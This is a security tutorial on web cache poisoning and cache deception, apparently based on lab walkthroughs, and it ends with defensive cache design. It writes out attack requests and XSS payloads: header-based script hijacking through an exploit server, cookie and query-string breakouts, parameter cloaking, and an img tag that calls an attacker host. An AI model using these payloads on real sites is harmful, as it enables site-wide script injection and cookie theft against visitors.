---
title: "Web Cache Poisoning and Deception"
description: "How unkeyed inputs let attackers poison shared caches, plus targeted poisoning, parameter cloaking, and defensive cache design."
category: "web-application"
date: 2026-03-02
tags: ["cache-poisoning", "cdn", "http"]
featured: false
draft: false
---

A shared cache is one of the best performance decisions a site can make, and one of the most dangerous places to leave an input unaccounted for. When a response depends on something the cache does not consider part of its key, an attacker can write a response for everyone else.

## Overview

Caches identify resources with a cache key, usually a combination of the request method, path, query string, and headers named in `Vary`. Any request input that changes the response but is absent from that key is **unkeyed**. Headers such as `X-Forwarded-Host`, cookies, and even individual query parameters are common culprits.

Cache *poisoning* stores a malicious response under a URL that other users request. Cache *deception* is the mirror image: the attacker tricks the cache into storing a victim's private response under a public path, then retrieves it. Both abuse the same gap between what the origin sees and what the cache believes it is storing.

## How it works

A useful test loop is: send a request with a unique cache-buster, observe whether the response says `X-Cache: hit` or `miss`, then remove the buster and check whether the malicious response is served for the clean URL. A `Vary` header reveals which request headers participate in the key. If a response reflects a header that is not listed there, the cache may store attacker-influenced content for every user.

Cache deception is the reverse trick. The attacker requests an authenticated page under a static-looking path, such as `/account/profile.css`. If the origin serves the profile but the cache classifies the path as a cacheable asset, the private response is stored under a public URL that the attacker can retrieve later.

## Walkthrough: from unkeyed header to targeted poisoning

**Unkeyed header.** The home page builds an absolute URL for `/resources/js/tracking.js` from `X-Forwarded-Host`. Requesting the page with `?cb=1234` and an attacker host changes the script import:

```http
GET /?cb=1234 HTTP/1.1
Host: LAB-ID.web-security-academy.net
X-Forwarded-Host: EXPLOIT-ID.web-security-academy.net
```

Hosting `alert(document.cookie)` at `/resources/js/tracking.js` on the exploit server, then replaying the request without the cache buster, poisons the page until the cache expires. Re-poisoning every few seconds keeps it live.

**Unkeyed cookie.** A cookie such as `fehost=prod-cache-01` reflected inside a double-quoted JavaScript object is equally dangerous. A value like `fehost=abc"-alert(1)-"abc` breaks out of the string and executes in every visitor's browser once cached.

**Multiple headers.** Some caches only misbehave when inputs are combined. A non-HTTPS value in `X-Forwarded-Scheme` triggers a 302 to the same URL over HTTPS, while `X-Forwarded-Host` controls the redirect target. Poisoning the `tracking.js` URL with a redirect makes every page that imports it load a script from the attacker. The lesson: the poisoned value need not be a response body; a cached redirect is just as effective.

**Targeted poisoning.** Param Miner reported an undocumented `X-Host` header used in the same script URL, but `Vary: User-Agent` meant only one browser profile would receive the cached response. Posting a comment containing `<img src="https://EXPLOIT-ID.web-security-academy.net/foo">` caused the victim's browser to reveal its `User-Agent` in the access log. Replaying the poisoned request with that exact header, and no cache buster, targeted the victim without affecting other users.

## Implementation flaws

**Unkeyed query string.** If changing the query string still returns a cache hit, the query is excluded from the key. A payload such as `GET /?evil='/><script>alert(1)</script>` is reflected and then served for `/` itself. An unkeyed `Origin` header makes a convenient cache buster during testing.

**Unkeyed parameter.** Sometimes the whole query is keyed except for one parameter. After Param Miner identified `utm_content`, the request `GET /?utm_content='/><script>alert(1)</script>` poisoned the home page while the key stayed clean.

**Parameter cloaking.** Semicolons can make two parsers see different parameter lists. Appending `;callback=alert(1)` to `utm_content=foo` leaves the cache key unchanged — it still treats the pair as one `utm_content` value — while the back end parses a second `callback` parameter and overrides the JSONP callback in `/js/geolocate.js`.

**Fat GET.** A `GET` request can carry a body. If the application prefers a body parameter over the query string but the cache keys only the URL, `callback=alert(1)` in the body controls the response while the key remains `?callback=setCountryCookie`.

**URL normalization.** A path such as `GET /random</p><script>alert(1)</script><p>foo` is encoded by the browser, but the cache may decode and normalize it before matching. The normalized request then hits a response poisoned with the raw path, and the victim's encoded URL executes the payload.

## Detection and prevention

Treat the cache key as a security boundary, not a performance detail:

- Inventory every input the origin consumes — headers, cookies, query parameters, and body fields — and either key it or stop reflecting it.
- Strip or normalize unknown request headers at the edge, and never let forwarding headers influence HTML or script URLs.
- Cache only static, user-independent responses; mark authenticated content `Cache-Control: private, no-store`.
- Normalize paths before keying, reject fat `GET` requests, and avoid semicolon parsing differences between edge and origin.
- During testing, always use a cache buster, confirm `X-Cache` behavior, and re-test with a clean URL after the TTL expires.

## Key takeaways

Cache poisoning turns a low-impact reflected input into stored, site-wide content. The root cause is almost always an unkeyed input, and the exploit is complete only when a victim requests the clean URL. Design caches to store exactly what they key, and to key everything that matters.
